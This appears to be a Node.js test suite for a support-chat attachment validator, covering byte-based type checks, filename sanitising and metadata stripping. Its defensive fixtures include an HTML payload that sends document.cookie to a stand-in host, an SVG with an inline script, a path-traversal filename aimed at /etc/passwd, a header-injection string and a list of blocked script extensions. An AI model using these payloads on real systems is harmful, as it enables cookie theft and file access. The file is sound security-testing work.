'use strict';
// What a customer may attach to a support chat, and how it is made safe to serve (src/attachments.js).
//
// The threat model here is that one person uploads a file and a DIFFERENT person - usually a staff
// member with far more access - opens it. So these checks are mostly about the gap between what a
// file claims to be and what it is, because that gap is where an attachment becomes an attack.
// Run: npm run test:attachments
const test = require('node:test');
const assert = require('node:assert/strict');
const {
  accept, sniff, safeName, headerSafe, looksLikeText, stripJpegMetadata, stripPngMetadata,
  AttachmentError, MAX_BYTES,
} = require('../src/attachments.js');

// ---------------------------------------------------------------- fixtures
const PNG = Buffer.concat([
  Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
  // IHDR
  (() => { const b = Buffer.alloc(25); b.writeUInt32BE(13, 0); b.write('IHDR', 4); return b; })(),
  // a tEXt chunk holding something the uploader would not want to share
  (() => {
    const data = Buffer.from('Comment\u0000taken at home, 51.5N 0.1W');
    const b = Buffer.alloc(12 + data.length);
    b.writeUInt32BE(data.length, 0); b.write('tEXt', 4); data.copy(b, 8);
    return b;
  })(),
  (() => { const b = Buffer.alloc(12); b.writeUInt32BE(0, 0); b.write('IEND', 4); return b; })(),
]);

const JPEG = Buffer.concat([
  Buffer.from([0xff, 0xd8]),                                    // SOI
  (() => {                                                      // APP1 / Exif with GPS text
    const payload = Buffer.from('Exif\u0000\u0000GPS 51.5074,-0.1278');
    const b = Buffer.alloc(4 + payload.length);
    b[0] = 0xff; b[1] = 0xe1; b.writeUInt16BE(payload.length + 2, 2); payload.copy(b, 4);
    return b;
  })(),
  (() => {                                                      // a segment that must survive
    const payload = Buffer.from('JFIF-ish');
    const b = Buffer.alloc(4 + payload.length);
    b[0] = 0xff; b[1] = 0xe0; b.writeUInt16BE(payload.length + 2, 2); payload.copy(b, 4);
    return b;
  })(),
  Buffer.from([0xff, 0xda, 0x00, 0x02]),                        // SOS
  Buffer.from('imagedata'),
]);

const GIF = Buffer.concat([Buffer.from('GIF89a'), Buffer.alloc(16)]);
const WEBP = Buffer.concat([Buffer.from('RIFF'), Buffer.alloc(4), Buffer.from('WEBP'), Buffer.alloc(8)]);
const ZIP = Buffer.concat([Buffer.from([0x50, 0x4b, 0x03, 0x04]), Buffer.alloc(30)]);
const LOG = Buffer.from('[12:01:44] [Server thread/INFO]: Done (3.918s)! For help, type "help"\n');

const refusal = (args) => {
  try { accept(args); return null; } catch (e) { return e; }
};

// ---------------------------------------------------------------- the type comes from the bytes
test('a real screenshot is accepted and shown in the page', () => {
  const r = accept({ bytes: PNG, name: 'crash.png' });
  assert.equal(r.mime, 'image/png');
  assert.equal(r.inline, true, 'a real PNG is safe to render');
});

test('an SVG renamed to .png is refused, however it is labelled', () => {
  const svg = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>');
  const e = refusal({ bytes: svg, name: 'screenshot.png' });
  assert.ok(e instanceof AttachmentError, 'an SVG pretending to be a PNG must not get through');
  assert.equal(e.status, 415);
  assert.match(e.message, /markup or script/i);
});

test('HTML renamed to .log is refused, because .log files are read as text', () => {
  const html = Buffer.from('<!doctype html><html><body><script>fetch("//evil.test/"+document.cookie)</script>');
  const e = refusal({ bytes: html, name: 'latest.log' });
  assert.ok(e instanceof AttachmentError);
  assert.match(e.message, /markup or script/i);
});

test('the formats a hosting ticket actually needs are accepted', () => {
  for (const [bytes, name, mime] of [
    [JPEG, 'photo.jpg', 'image/jpeg'], [GIF, 'clip.gif', 'image/gif'], [WEBP, 'shot.webp', 'image/webp'],
    [ZIP, 'world.zip', 'application/zip'], [LOG, 'latest.log', 'text/plain; charset=utf-8'],
  ]) {
    const r = accept({ bytes, name });
    assert.equal(r.mime, mime, `${name} should be ${mime}`);
  }
});

test('an archive or a log is never rendered in the page, only downloaded', () => {
  assert.equal(accept({ bytes: ZIP, name: 'world.zip' }).inline, false);
  assert.equal(accept({ bytes: LOG, name: 'latest.log' }).inline, false);
});

test('a text extension is kept, so a config stays a config', () => {
  assert.equal(accept({ bytes: Buffer.from('view-distance=10\n'), name: 'server.properties' }).name, 'server.properties');
  assert.equal(accept({ bytes: Buffer.from('spawn-limits:\n  monsters: 70\n'), name: 'bukkit.yml' }).name, 'bukkit.yml');
});

test('active content is refused by extension with a reason worth reading', () => {
  for (const name of ['payload.svg', 'page.html', 'plugin.jar', 'tool.exe', 'run.sh', 'shell.php']) {
    const e = refusal({ bytes: Buffer.from('anything at all'), name });
    assert.ok(e instanceof AttachmentError, `${name} should be refused`);
    assert.equal(e.status, 415);
    assert.ok(e.message.length > 20, `${name} should say why, not just "no"`);
  }
});

test('a binary nobody recognises is refused rather than stored as text', () => {
  const e = refusal({ bytes: Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x02, 0x00, 0x00]), name: 'thing.bin' });
  assert.ok(e instanceof AttachmentError);
  assert.match(e.message, /not accepted/i);
});

test('empty and oversized uploads are refused', () => {
  assert.equal(refusal({ bytes: Buffer.alloc(0), name: 'x.png' }).status, 400);
  assert.equal(refusal({ bytes: Buffer.alloc(MAX_BYTES + 1), name: 'big.zip' }).status, 413);
});

// ---------------------------------------------------------------- the name is ours, not theirs
test('a traversal filename cannot survive, because the extension is rewritten from the bytes', () => {
  const r = accept({ bytes: PNG, name: '../../../../etc/passwd' });
  assert.equal(r.name, 'passwd.png');
  assert.ok(!r.name.includes('..') && !r.name.includes('/'), 'no path survives');
});

test('a double extension does not get through, even on a genuine image', () => {
  // The extension check runs first, so skin.png.php is refused outright rather than cleaned up -
  // the safer of the two, since a real screenshot is never named that way.
  assert.equal(refusal({ bytes: PNG, name: 'skin.png.php' }).status, 415);
  assert.equal(refusal({ bytes: PNG, name: 'shell.php' }).status, 415);
  // And were an extension ever missing from that list, the stored name still comes from the bytes.
  const cleaned = safeName('skin.png.php', 'png');
  assert.ok(cleaned.endsWith('.png'), `expected a .png name, got ${cleaned}`);
  assert.ok(!cleaned.includes('.php'), 'the script extension is gone either way');
});

test('quotes and newlines cannot break out of the Content-Disposition header', () => {
  const r = accept({ bytes: PNG, name: 'evil".png' });
  assert.ok(!r.name.includes('"'));
  assert.ok(!headerSafe('a"b\r\nX-Evil: 1').match(/["\r\n]/), 'headerSafe strips what would split a header');
});

test('a nameless upload still gets a usable name', () => {
  assert.equal(accept({ bytes: PNG, name: '' }).name, 'attachment.png');
  assert.equal(safeName('...', 'png'), 'attachment.png');
});

// ---------------------------------------------------------------- metadata
test("a photo's Exif is removed, and the image survives", () => {
  const r = accept({ bytes: JPEG, name: 'photo.jpg' });
  assert.ok(r.strippedBytes > 0, 'something was removed');
  assert.ok(!r.data.includes(Buffer.from('GPS 51.5074')), 'the GPS data is gone');
  assert.ok(r.data.includes(Buffer.from('JFIF-ish')), 'the segment that is not metadata stayed');
  assert.ok(r.data.includes(Buffer.from('imagedata')), 'the image data stayed');
  assert.equal(r.data[0], 0xff, 'still a JPEG');
  assert.equal(r.data[1], 0xd8);
});

test("a PNG's text chunks are removed, and the structure survives", () => {
  const r = accept({ bytes: PNG, name: 'crash.png' });
  assert.ok(!r.data.includes(Buffer.from('taken at home')), 'the comment is gone');
  assert.ok(r.data.includes(Buffer.from('IHDR')), 'the header chunk stayed');
  assert.ok(r.data.includes(Buffer.from('IEND')), 'the end chunk stayed');
  assert.equal(r.data.subarray(0, 8).toString('hex'), '89504e470d0a1a0a', 'still a PNG');
});

test('metadata stripping leaves a file it does not understand alone', () => {
  const odd = Buffer.from([0xff, 0xd8, 0x00, 0x01]);
  assert.deepEqual(stripJpegMetadata(odd), odd);
  assert.deepEqual(stripPngMetadata(Buffer.from('not a png')), Buffer.from('not a png'));
});

// ---------------------------------------------------------------- helpers
test('sniff reads the bytes and ignores everything else', () => {
  assert.equal(sniff(PNG).ext, 'png');
  assert.equal(sniff(Buffer.from('<svg>')), null);
});

test('looksLikeText rejects binary wearing a text name', () => {
  assert.equal(looksLikeText(LOG), true);
  assert.equal(looksLikeText(Buffer.from([0x00, 0x01, 0x02])), false, 'NUL bytes are not text');
  assert.equal(looksLikeText(Buffer.from('stack trace\n\tat Foo.java:1\n')), true);
});
